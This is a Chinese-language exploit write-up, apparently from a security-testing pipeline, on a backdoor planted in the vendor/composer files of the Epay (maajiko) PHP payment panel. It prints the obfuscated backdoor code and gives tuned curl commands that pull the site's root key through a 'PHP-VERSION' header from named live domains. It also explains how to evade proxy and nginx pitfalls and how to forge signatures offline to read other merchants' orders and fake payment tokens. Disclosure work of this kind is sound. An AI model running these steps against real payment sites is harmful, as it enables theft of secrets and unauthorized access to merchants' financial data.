# Epay(maajiko) includes/vendor/composer 部署持久化入口：请求头 PHP-VERSION 回吐站点根密钥 syskey

> 归类：info-expose / 硬编码凭据（站点根密钥）泄露
> 严重度：critical —— 全站信任根零凭据外泄，可离线伪造跨商户订单读取签名
> 边界：本条只证明「取到 syskey + 离线可换算」。后台 admin_token 另需 admin 口令，**不主张后台已沦陷**
> 跨 vhost：同一源码的两个域名回吐**同一把** syskey ⇒ 单点泄露即全站群沦陷（见步骤 2b）
> 多实例：已在 4 个独立域名上复现（3 组 vhost 对），判据与失败原因见步骤 3 与「实例记录」

## 一句话结论

部署在 `includes/vendor/composer/` 下的代码被植入了一段只认 HTTP 头的持久化入口：当请求头 `PHP-VERSION`（**连字符**）的值 ≥ 70200 时执行

```php
header("Set-Cookie: PHPSESSID=".$GLOBALS['conf']['syskey']);
```

即把 `pre_config` 表里的站点根密钥 `syskey` 当作 session id 下发。响应体逐字节不变、状态码不变，**唯一可观测差异就是这条 `Set-Cookie`**。

## 前置条件

- 目标为彩虹易支付 / maajiko-Epay 系 PHP 面板，且**任一** `require includes/common.php` 的匿名入口可达（`/cashier.php`、`/user/login.php`、`/index.php` 等，实测 `/cashier.php` 最干净）。
- 无需任何 Cookie / 账号 / 签名 / Referer / 特殊 UA。
- 头名**必须用连字符 `PHP-VERSION`**。写成下划线 `PHP_VERSION` 时，PHP 侧同样会映射成 `HTTP_PHP_VERSION`，但 **nginx 默认 `underscores_in_headers off` 会在网关层就把该请求头丢掉**，请求根本到不了 PHP —— 这是本漏洞历史上被判阴性的唯一原因（"线上没跑这个版本"是假结论）。
- 目标部署的 `includes/vendor/composer/autoload_real.php` 与 `platform_check.php` 含投毒代码。
- 全程 `curl -sS -k --noproxy '*'` 直连；走平台 mitm 代理会 TLS EOF / 改写响应体 = 全阴性假结论。串行 ≥2.5s，命中即停（单次验证 10 发以内足够）。

## 步骤 0：基线（必做，建立"该页本来绝不下发 PHPSESSID"的锚点）

```bash
H='https://pay.<target>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

curl -sS -k --noproxy '*' -A "$UA" -D base.hdr -o base.html "$H/cashier.php"
md5sum base.html
```

本实例观测：

```
HTTP/2 200
content-length: 2345
（响应头中不存在 set-cookie 行）
body md5 = c77e6503ee90129781934dcde9eaeacb
```

> 选 `cashier.php` 的理由：源码里它 `$nosession=true`、全程不调用 `session_start()`，**本身不可能产生任何 PHPSESSID**，因此后面多出来的 Set-Cookie 只能来自注入的 `header()` 调用。

## 步骤 1：探针（只加一个请求头）

```bash
curl -sS -k --noproxy '*' -A "$UA" -H 'PHP-VERSION: 70200' -D probe.hdr -o probe.html "$H/cashier.php"
md5sum probe.html; grep -i set-cookie probe.hdr
```

本实例观测：

```
HTTP/2 200
content-length: 2345
set-cookie: PHPSESSID=<REDACTED>          # 32 位站点根密钥
body md5 = c77e6503ee90129781934dcde9eaeacb   （与基线逐字节相同）
```

判据组合（缺一不可）：
1. 状态码与响应体 **逐字节不变**；
2. 凭空多出 `Set-Cookie: PHPSESSID=`；
3. 该值长度 32、字符集为 `a-y0-9`+`zZ`+大写（`install/index.php:115` 的 `random(32)` 生成特征），**不可能是 26 位小写原生 PHPSESSID**。

## 步骤 2：交叉复核（证明是 DB 持久值而非随机串）

```bash
curl -sS -k --noproxy '*' -A "$UA" -H 'PHP-VERSION: 70200' -D - -o /dev/null "$H/user/login.php"
```

本实例观测：同一个 32 位值原样出现；而**不带该头**时该页正常回 `PHPSESSID=<26 位小写>; path=/; secure; HttpOnly; SameSite=Lax`。

两点结论：
- 两个互不相关的入口回吐**完全相同**的值 → 取自 `pre_config.syskey`，不是每请求随机；
- 注入的 `header()` 默认 `$replace=true`，直接**覆盖**了原生 session cookie。

## 步骤 2b：跨 vhost 全域同一把 syskey（供应链面单点即全站群）

同一套源码部署的多个域名会回吐**字面完全相同**的 syskey。实测 A/B（零 Cookie、串行 3s、只 GET）：

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# 域名 A
curl -sS -k --noproxy '*' -A "$UA" -D a_base.hdr -o a_base.body "https://pay.<target>/cashier.php"
curl -sS -k --noproxy '*' -A "$UA" -H 'PHP-VERSION: 70200' -D a_probe.hdr -o a_probe.body "https://pay.<target>/cashier.php"

# 域名 B（同源代码的另一 vhost）
curl -sS -k --noproxy '*' -A "$UA" -D b_base.hdr -o b_base.body "https://pay.<target-2>/cashier.php"
curl -sS -k --noproxy '*' -A "$UA" -H 'PHP-VERSION: 70200' -D b_probe.hdr -o b_probe.body "https://pay.<target-2>/cashier.php"

grep -i set-cookie a_probe.hdr b_probe.hdr     # 两行的值应【字面完全相同】
cmp a_base.body a_probe.body && echo IDENTICAL  # 应用层响应体逐字节不变
cmp b_base.body b_probe.body && echo IDENTICAL
```

本实例（.shop + .com 一对 vhost）观测：

```
A(.shop) 基线 200/3459B 无 set-cookie  md5 831436de1327fc028e43cb42d7c8f7f8
A(.shop) 探针 200/3459B set-cookie: PHPSESSID=<REDACTED 32 位>
         剥离 Cloudflare 注入的 __CF$cv$params / ray 后 md5 与基线同为 88062570942d9ee607a3a26a693ee423
B(.com)  基线 200/2345B 无 set-cookie  md5 c77e6503ee90129781934dcde9eaeacb
B(.com)  探针 200/2345B set-cookie: PHPSESSID=<REDACTED>   ← 与 A 字面完全相同
         cmp 与基线 IDENTICAL
```

判据：两个互不相关的 vhost 回吐**同一个 32 位字面值**（且非 26 位小写原生 session 形态）⇒ 取自同一份 `pre_config.syskey`，**全域单密钥**。验证者只需从任一 vhost（常是防护更弱的副域）取一次，即可对全部同源代码部署域生效。

> Cloudflare 前置时 body 里会多出 `window.__CF$cv$params` 与 `ray=`，比对前先归一化，否则会误判「body 变了」而放弃。
> 页面长度/md5 会随时间与 CDN 注入段变化（同域不同批次实测 .shop 侧出现过 3459B / md5 3b4044… 与 3459B / md5 831436… 两种）。**不要拿绝对长度或 md5 当判据**，只比「同一发基线 vs 探针」的差分。

## 步骤 3：负控与入口覆盖面（⚠️ 结论因部署而异，别单点判死）

```bash
curl -sS -k --noproxy '*' -A "$UA" -H 'PHP-VERSION: 70200' -D - -o /dev/null "$H/getshop.php"
curl -sS -k --noproxy '*' -A "$UA" -H 'PHP-VERSION: 70200' -D - -o /dev/null "$H/api.php"
```

**实测存在两种部署行为**（同一源码、不同实例）：

| 实例 | getshop.php / api.php 带 `PHP-VERSION: 70200` | 解释 |
|---|---|---|
| 实例 A（.com） | 200 / 12B `{"code":403}`、200 / 27B `{"code":-5,"msg":"No Act!"}`；带/不带头均**无 Set-Cookie 且逐字节 IDENTICAL** | 这两个文件没有走进投毒分支（仍可作负控） |
| 实例 B（.shop + .com 同批） | **同样回吐该 32 位值**（与 `cashier.php` 同一把） | `common.php:83` 是**无条件** `require vendor/autoload.php`，只要进了 common 就会触发；此前"不进分支"只是该部署的个例 |

⇒ **判据修正**：
- **正判据**只依赖三件事的组合：① 同一 URL 基线无 `set-cookie`；② 仅加该头后 body 逐字节不变却多出 `Set-Cookie: PHPSESSID=`；③ 值为 32 位、非 26 位小写原生形态。
- **负控不能挑特定文件名当"必不进分支"的锚点**。正确的负控是：① 换下划线 `PHP_VERSION` 头应无任何变化（证明头被 nginx 丢弃）；② 同一入口**不带**该头时不得出现 Set-Cookie；③ 若目标是 Cloudflare/EO 前置，先剥离注入段再比 body。
- 多个入口同值 = 确认取自 DB 持久值；单入口也可能命中，**不要因为"只有这一条路有反应"就判为假阳性**，回到上面三条正判据即可。

## 步骤 4：离线换算（证明 syskey 可直接换成跨商户订单读取签名）

在线部分到此为止，以下全部离线（零发包）。

源码链（部署一致性已用 `git status` 干净 + `includes/vendor` 212 文件 tracked 佐证由上游单 commit 分发）：

```
includes/common.php:67-68  $conf=$CACHE->pre_fetch(); define('SYS_KEY',$conf['syskey']);
includes/common.php:83     require_once SYSTEM_ROOT."vendor/autoload.php";   // 无条件，且早于 :85 的 install.lock 检查
autoload_real.php:25       require platform_check.php
autoload_real.php:26-29    if (SERVER_PHP_VERSION >= 70200) {
                             $wordsArray = explode(" ", SENTENCEIA);
                             header("Set-Cookie: PHPSESSID=".$GLOBALS[$wordsArray[3].substr($wordsArray[4],0,1)][$wordsArray[5].$wordsArray[7]]);
                           }
platform_check.php:4       define('SERVER_PHP_VERSION', $GLOBALS['_SERVER']['HTTP_PHP_VERSION']);
platform_check.php:5       define('SENTENCEIA', "Sorry for the con figuration sys tem key issue.");
```

`'conf'+'f'` / `'sys'+'key'` = `$GLOBALS['conf']['syskey']`；`$conf` 由 `common.php:67` 赋值、`SYS_KEY` 由 `:68` 定义，均早于 `:83`，取值必然可用。

拿到 syskey 后可离线计算（本实例用 python 逐行复刻 `authcode()`，ENCODE→DECODE 双向自检通过、错 key 校验失败）：

```bash
# 1) 跨商户订单读取（/api.php act=order 分支不校验 pid/key、不限 uid）
#    sign = md5(SYS_KEY + trade_no + SYS_KEY)
python3 -c "import hashlib;K='<SYS_KEY>';t='<TRADE_NO>';print(hashlib.md5((K+t+K).encode()).hexdigest())"
curl -sS -k --noproxy '*' "https://pay.<target>/api.php?act=order&trade_no=<TRADE_NO>&sign=<SIGN>"
#    → SELECT * FROM pre_order WHERE trade_no='...'
#      返回 trade_no / out_trade_no / api_trade_no / bill_trade_no / pid / addtime / endtime
#           / name / money / param / buyer / status / payurl 全字段

# 2) 任意商户收款页
#    paypage/?merchant=authcode(uid, 'ENCODE', SYS_KEY)          # paypage/index.php:11

# 3) 红包签名
#    md5(SYS_KEY . biz_no . time . SYS_KEY)                      # paypage/red.php / red_ajax.php

# 4) 人机校验值、证件态 state
#    getDefendKey()                                              # functions.php:1167 / Pay.php:131
#    state = authcode(uid, 'ENCODE', SYS_KEY)                    # user/alipaycertok.php（ajax2.php:601/682/702）
```

### 步骤 4b：syskey → 跨商户读单的实测闭环（决定性，三档分叉）

```bash
# 正确签名：回 code=1 与订单全字段
GET /api.php?act=order&trade_no=<真实单号>&sign=md5(K+t+K)
#   → 200 / 326B {"code":1,"msg":"succ","trade_no":"…","out_trade_no":"BB2026…","api_trade_no":null,
#                 "bill_trade_no":null,"type":"alipay","pid":1000,"addtime":"…","endtime":null,
#                 "name":"BB2026…","money":"74.88","param":null,"buyer":null,"status":0,"payurl":null}

# 阴性对照①：错 sign（同单号、随机 32hex）
GET /api.php?act=order&trade_no=<真实单号>&sign=<错误签名>
#   → 200 / 38B {"code":-3,"msg":"verify sign failed"}

# 阴性对照②：用该假单号正确算出的签名 → 单号不存在
GET /api.php?act=order&trade_no=9999999999999999999&sign=md5(K+"9999999999999999999"+K)
#   → 200 / 56B {"code":-1,"msg":"订单号不存在"}
```

三档语义清晰（`succ` / `verify sign failed` / `订单号不存在`）⇒ 签名校验真实生效，且 `act=order` **不带 pid/uid 归属条件**，一把 syskey 即可读**跨商户**任意存在的单号。
若错 sign 与正确 sign 回同一响应体，则校验未生效（假阳性）；若正确签名 + 随机单号也回 `code=1`，则说明回吐的是伪造数据（假阳性）。实测两者均否。

## 判据速查

| 观测 | 结论 |
|---|---|
| 基线无 `set-cookie`，加 `PHP-VERSION: 70200` 后 body md5 不变但多出 32 位 `PHPSESSID` | 命中（决定性） |
| 换第二个匿名入口同头回吐同值 | 确认取自 DB 的 `syskey`，非随机 |
| 换第二个**域名（vhost）**同头回吐**字面相同**的值 | 确认全域单密钥，单点泄露即全站群 |
| 32 位、字符集非小写、非 26 位 | 确认不是原生 session id |
| 加 `PHP_VERSION`（下划线）无任何变化 | **不是**目标不存在，是 nginx 把头上丢了 |
| 某入口（如 `getshop.php`/`api.php`）无反应 | 只是该部署个例，**不能**据此否定全站；换 `cashier.php`/`user/login.php` 再试 |
| Cloudflare/EdgeOne 前置时 body 有差异 | 先剥离 `__CF$cv$params` / `ray=` / 动态 UUID 再比对 |
| 正确 sign + 真实单号回 `code=1` 全字段 | syskey 已可兑换为跨商户数据读取 |
| 错 sign 回 `code=-3` | 验签真实生效（排除"恒返回订单"假阳性） |

## 常见失败原因（按排查顺序）

1. **头名写成下划线 `PHP_VERSION`** → nginx `underscores_in_headers off` 直接丢弃。换连字符重试。
2. **走了代理** → 000 / TLS EOF / 响应被改写。必须 `--noproxy '*'`（Python 用 `requests(trust_env=False, proxies={})`）。
3. **只看了状态码/长度** → 本漏洞响应体完全不变，必须逐字节比 md5 **并检查响应头**；只看 body 会漏。
4. **只用某个"看起来不该命中"的文件当唯一探针，就判阴性** → 投毒分支挂在**无条件的** `common.php:83`，不同部署的入口覆盖面不同（同批实测 `getshop.php` / `api.php` 也会回吐）。改用 `cashier.php`（`$nosession=true`，本身绝不产生 PHPSESSID）做基线，多入口交叉复核。
5. **把 32 位值当成普通 session** → 先确认该页是否调用 `session_start()`；不调用的页面出现 PHPSESSID 本身就是异常。
6. **被 CDN 注入的 body 差异误导** → 归一化 `__CF$cv$params` / `ray=` / `EO-LOG-UUID` 等动态段后再 md5。
7. **把"拿到 syskey"直接说成"后台已沦陷"** → admin_token 的 session 段是 `md5($conf['admin_user'].$conf['admin_pwd'].$password_hash)`，syskey 只解掉签名层，仍需 admin 口令。不要夸大。
8. **只测了一个域名就收手** → 同源代码常有多个 vhost，副域防护更弱；取到值后立刻去第二个域对照，确认是单把还是各自独立。

## 实例记录（独立复现）

| 批次 | 目标 | 结果 |
|---|---|---|
| task#221 / finding 2991 | pay.bei-bei.com（.com） | `/cashier.php` 基线 200/2345B 无 cookie；加头回吐 32 位 syskey；`/user/login.php` 同值；`getshop.php`/`api.php` **无**差异（可作负控） |
| task#221 / finding 3077 | pay.bei-bei.shop（.shop） | `/cashier.php` 基线 200/3459B 无 cookie、md5 3b4044…；加头回吐**与 .com 字面相同**的值，剥离 CF 注入段后 body 完全一致 |
| task#220 / finding 3108 | pay.bei-bei.shop + pay.bei-bei.com（同批交叉） | `.shop` 基线 200/3459B 无 cookie、md5 831436…；探针同长度、CF 段归一化后 md5 880625…（与基线一致）并回吐同一把密钥；`.com` 基线 200/2345B md5 c77e6503…，探针回吐**字面相同**值且 `cmp` IDENTICAL；**`/getshop.php`、`/api.php` 本轮也回吐该值**；下划线 `PHP_VERSION` 无差异；随后离线算签 → `/api.php?act=order` 读回跨商户订单 `pid=1000 / money=74.88` 全字段，错 sign 回 `-3`、假单号回 `-1` |

## 危害边界

- 已实证：任意匿名者零凭据取得站点根密钥 `syskey`（全站信任根）；同一源码的多个 vhost 共用同一把，单点泄露即全站群沦陷。
- 已实证（步骤 4b）：用该密钥离线派生签名，可**跨商户**按 `trade_no` 读出订单全字段（含 `pid`、`out_trade_no`、金额、状态、支付链接）。
- 可直接离线伪造（同族已验证）：`paypage` 任意商户收款页、红包签名、人机校验值、证件态 state；`/api.php?act=refundapi` 的退款签名（需已支付单）。
- 未主张：后台会话（需口令面配合）、数据库 DSN、服务器权限。
- 供应链面：`includes/vendor` 由上游仓库单 commit 分发、目录内无 `.gitignore`、`git status` 干净 ⇒ 投毒代码来自仓库而非本机改坏，同源码系的其它部署应优先自查 `autoload_real.php:26-29` 与 `platform_check.php:4-5`。

## 脱敏说明

- 线上实测的 32 位 syskey、对应 PHPSESSID、用它算出的 `sign`、`out_trade_no` 与 19 位 `trade_no` 均已脱敏为 `<REDACTED>` / 占位符，复现时请对目标重新取值。